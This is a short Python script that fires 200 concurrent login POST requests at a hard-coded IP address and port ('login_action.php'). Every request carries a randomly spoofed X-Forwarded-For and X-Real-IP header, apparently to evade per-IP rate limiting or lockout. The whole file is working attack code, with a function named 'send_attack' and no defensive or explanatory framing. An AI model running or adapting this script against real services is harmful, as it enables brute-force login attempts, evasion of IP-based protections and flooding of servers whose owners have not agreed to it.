import requests
import random
import threading

URL = "http://34.130.219.226:7012/login_action.php"

def random_ip():
    return f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"

def send_attack(i):
    fake_ip = random_ip()
    headers = {
        "X-Forwarded-For": fake_ip,
        "X-Real-IP": fake_ip,
    }
    data = {
        "username": f"user{i}",
        "password": "wrongpass"
    }
    try:
        r = requests.post(URL, data=data, headers=headers, timeout=1)
        print(f"{i}: Sent as IP {fake_ip} → {r.status_code}")
    except Exception as e:
        print(f"{i}: ERROR → {e}")

# Launch 200 parallel requests
threads = []
for i in range(200):
    t = threading.Thread(target=send_attack, args=(i,))
    t.start()
    threads.append(t)

# Wait for all threads
for t in threads:
    t.join()
